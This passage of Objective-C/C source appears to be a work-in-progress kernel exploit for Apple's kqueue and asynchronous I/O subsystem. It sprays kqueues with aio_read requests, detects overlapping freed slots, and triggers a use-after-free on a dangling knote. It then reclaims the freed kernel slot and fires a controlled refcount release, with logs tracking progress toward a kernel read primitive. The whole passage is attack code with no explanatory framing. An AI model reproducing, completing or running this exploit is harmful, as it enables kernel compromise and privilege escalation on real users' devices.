            if (vq[i] < 0) continue;
            uint64_t tag = 0xD205B2000000ULL | ((uint64_t)r << 8) | (uint64_t)i;
            p205_fill_file_cb(&vcb[i], file, rbuf, 16, SIGEV_KEVENT, vq[i], tag);
            if (p205_do_aio_read(&vcb[i]) == 0) vOk++;
        }
        usleep(20000);

        uint64_t ovVal[4]; uint64_t ovTag[4]; int ovIdxArr[4]; int ovN = 0;
        for (int i = 0; i < 4; i++) {
            uint64_t tS[16], tU[16];
            int nn = p205_harvest_sdata(vq[i], tS, tU, 16, NULL);
            for (int j = 0; j < nn; j++) {
                for (int a = 0; a < nPre; a++) {
                    if (tS[j] == preSd[a]) {
                        int dupf = 0;
                        for (int k = 0; k < ovN; k++) if (ovVal[k] == tS[j]) dupf = 1;
                        if (!dupf && ovN < 4) { ovVal[ovN] = tS[j]; ovTag[ovN] = tU[j]; ovIdxArr[ovN] = i; ovN++; }
                    }
                }
            }
        }
        p205_log([NSString stringWithFormat:@"[r%d] <=4 spray ok=%d OVERLAP=%d", r, vOk, ovN]);
        if (ovN == 0) {
            /* SAFETY LAW (from 17:35:49 panic): closing `keep` when it still holds knotes and spray MISSED
               the freed slot detaches a knote whose awe has rc==0 -> underflow panic on an UNRECLAIMED slot.
               Leak `keep` and its spray kqueues instead so NO second-put fires on an unverified target. */
            if (nLeakedKeeps < 96) leakedKeepFds[nLeakedKeeps++] = keep;
            for (int i = 0; i < 4; i++) {
                if (vq[i] >= 0 && nLeakedSpray < 384) leakedSprayFds[nLeakedSpray++] = vq[i];
            }
            p205_log([NSString stringWithFormat:@"  [r%d] OVERLAP=0 with keep totKev=%d -> LEAKING keep + spray fds (no close; nLeakedKeeps=%d). Continuing hunt for an OVERLAPPED round.", r, totKevPre, nLeakedKeeps]);
            (void)leakedKeepFds; (void)leakedSprayFds;
            if (nLeakedKeeps >= 80) { p205_log(@"leak cap approaching — clean stop without touching leaked kqueues."); break; }
            continue;
        }

        /* OVERLAP FOUND — lock targets and proceed to Stage D */
        overlapRound = r;
        X = ovVal[0];
        overlapNewTag = ovTag[0];
        for (int i = 0; i < 4; i++) vskq[i] = vq[i];
        kqT = vskq[ovIdxArr[0]];
        p205_log([NSString stringWithFormat:@"[S2] OVERLAP FOUND r=%d X=0x%llx keep=%d kqT=%d overlapNewTag=0x%llx (leaving other spray kqueues untouched)", r, (unsigned long long)X, keep, kqT, (unsigned long long)overlapNewTag]);

        /* Stage D1: first close(keep) -> proven clean put on live W */
        p205_log([NSString stringWithFormat:@"[S2-D1] closing keep=%d NOW (expected to drop aliased W refcount by 1 and SURVIVE)...", keep]);
        close(keep); keep = -1;
        p205_log(@"[S2-D1] SURVIVED close(keep) #1 — refcount debt (-1) applied to W while K_t on kqT remains attached.");
        break;
    }

    g_p205_closer_stop = 1;
    __sync_lock_test_and_set(&g_p205_closer_go, 0);
    pthread_join(closer, NULL);

    if (overlapRound < 0 || X == 0 || kqT < 0) {
        p205_log([NSString stringWithFormat:@"[S2] No overlap captured this tap (eagainHits=%d) — clean stop, nothing left under-counted by us.", eagainHits]);
        close(file); free(rbuf); free(cbCal); free(occ);
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return [NSString stringWithFormat:@"p205h: no overlap this run (eagain=%d); clean stop. Log p205h_log.txt", eagainHits];
    }

    int nKt = p205h_count_sdata(kqT, X);
    p205_log([NSString stringWithFormat:@"[S2] verify K_t on kqT=%d: knotes with sdata==X(0x%llx) = %d", kqT, (unsigned long long)X, nKt]);
    if (nKt == 0) {
        p205_log(@"[S2] K_t knote no longer attached on kqT — clean stop without blind release.");
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return @"p205h: overlap hit but K_t vanished before D2; clean stop. Log p205h_log.txt";
    }

    /* Stage D2: free W via kevent drain (frees at last ref 1->0 after doneq unlink) and check if K_t stays dangling */
    int nAfterK = 0;
    if (keventKeepsKnote) {
        p205_log([NSString stringWithFormat:@"[S2-D2A] TestC says kevent KEEPS knote -> non-blocking kevent(kqT=%d) NOW to unlink W from doneq and drop last ref 1->0 (clean free)...", kqT]);
        struct kevent kevs[16];
        struct timespec tsZero = {0, 0};
        errno = 0;
        int kr = kevent(kqT, NULL, 0, kevs, 16, &tsZero);
        int ke = errno;
        usleep(5000);
        nAfterK = p205h_count_sdata(kqT, X);
        p205_log([NSString stringWithFormat:@"[S2-D2A] SURVIVED kevent(kqT) ret=%d errno=%d — K_t knotes with sdata==X still attached: %d", kr, ke, nAfterK]);
    } else {
        p205_log([NSString stringWithFormat:@"[S2-D2B] TestC says kevent DETACHES knote — running 6 churn threads during kevent(kqT=%d) to refill X in per-CPU magazines...", kqT]);
        g_p205h_churn_stop = 0;
        g_p205h_churn_file = file;
        enum { NTH = 6 };
        pthread_t ths[NTH];
        for (int i = 0; i < NTH; i++) {
            ths[i] = NULL;
            if (pthread_create(&ths[i], NULL, p205h_churn_thread, NULL) != 0) ths[i] = NULL;
        }
        usleep(5000);
        p205_log(@"[S2-D2B] churn steady — calling non-blocking kevent(kqT) under concurrent in-type churn (fsync receipt)...");
        struct kevent kevs[16];
        struct timespec tsZero = {0, 0};
        int kr = kevent(kqT, NULL, 0, kevs, 16, &tsZero);
        __sync_lock_test_and_set(&g_p205h_churn_stop, 1);
        for (int i = 0; i < NTH; i++) if (ths[i]) pthread_join(ths[i], NULL);
        usleep(5000);
        nAfterK = p205h_count_sdata(kqT, X);
        p205_log([NSString stringWithFormat:@"[S2-D2B] SURVIVED kevent+churn ret=%d — K_t knotes with sdata==X still attached: %d", kr, nAfterK]);
    }

    if (nAfterK == 0) {
        p205_log(@"[S2] K_t knote was removed during kevent drain — slot free happened with knote detached (clean state). Stopping cleanly (no blind put).");
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return @"p205h: D2 clean stop (knote removed during drain). Log p205h_log.txt";
    }

    p205_log([NSString stringWithFormat:@"[S2-UAF] DANGLING KNOTE LIVE: knote on kqT=%d still points at freed slot X=0x%llx. Running tracked in-type reclaim...", kqT, (unsigned long long)X]);

    /* Stage D3: bounded in-type reclaim spray for slot X (keep K_t on kqT untouched) */
    int reclaimedIdx = -1;
    uint64_t reclaimTag = 0;
    int rkq[18]; for (int i = 0; i < 18; i++) rkq[i] = -1;
    struct aiocb *rcbs = calloc(18, sizeof(struct aiocb));  /* heap, never freed */
    int totalSpray = 0;

    for (int batch = 0; batch < 3 && reclaimedIdx < 0; batch++) {
        int base = batch * 6;
        for (int i = 0; i < 6; i++) {
            int idx = base + i;
            rkq[idx] = kqueue();
            if (rkq[idx] < 0) continue;
            uint64_t tag = 0xD205C3000000ULL | ((uint64_t)batch << 16) | (uint64_t)i;
            p205_fill_file_cb(&rcbs[idx], file, rbuf, 16, SIGEV_KEVENT, rkq[idx], tag);
            if (p205_do_aio_read(&rcbs[idx]) == 0) totalSpray++;
        }
        usleep(20000);
        for (int i = 0; i < 6; i++) {
            int idx = base + i;
            if (rkq[idx] < 0) continue;
            uint64_t tS[16], tU[16];
            int nn = p205_harvest_sdata(rkq[idx], tS, tU, 16, NULL);
            for (int j = 0; j < nn; j++) {
                if (tS[j] == X && reclaimedIdx < 0) { reclaimedIdx = idx; reclaimTag = tU[j]; }
            }
            /* If Batch-A behavior (kevent keeps knotes), drain these normal new awes from doneq to release
             * proc budget while their knote ref keeps them pinned alive in slots (verified knote stays). */
            if (keventKeepsKnote) {
                struct kevent tmpEv[8]; struct timespec ts0 = {0, 0};
                (void)kevent(rkq[idx], NULL, 0, tmpEv, 8, &ts0);
            }
        }
        p205_log([NSString stringWithFormat:@"[S2-D3] reclaim batch %d done: cumulative sprayOk=%d, slot X reclaimed=%d", batch, totalSpray, reclaimedIdx >= 0]);
        if (reclaimedIdx < 0 && !keventKeepsKnote) {
            /* cannot budget-drain unreaped KEVENT awes via kevent safely in this branch -> only 1 batch of 6 */
            break;
        }
    }

    if (reclaimedIdx < 0) {
        p205_log([NSString stringWithFormat:@"[S2-D3] Slot X=0x%llx not reclaimed by bounded spray (totalSpray=%d). Leaving K_t dangling on open kqT=%d for inspection — clean stop (no blind release). hasKread=NO.", (unsigned long long)X, totalSpray, kqT]);
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return @"p205h: dangling knote live but X not reclaimed in bound — clean stop. Log p205h_log.txt";
    }

    p205_log([NSString stringWithFormat:@"[S2-D3] UAF RECLAIM VERIFIED: X=0x%llx now occupied by fresh spray awe (reclaimTag=0x%llx). Firing tracked 3rd-put close(kqT=%d)...", (unsigned long long)X, (unsigned long long)reclaimTag, kqT]);
    close(kqT); kqT = -1;
    p205_log(@"[S2-D4] SURVIVED 3rd-put close(kqT) on UAF-RECLAIMED awe slot X — controlled refcount release on target slot achieved (NOT underflow). hasKread=NO. Leaving all rkq kqueues open to prevent uncontrolled extra puts.");
    if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
    return [NSString stringWithFormat:@"p205h: UAF RECLAIM + TRACKED 3rd-put SURVIVED on X=0x%llx! Log Documents/p205h_log.txt (hasKread=NO).", (unsigned long long)X];
}

@end
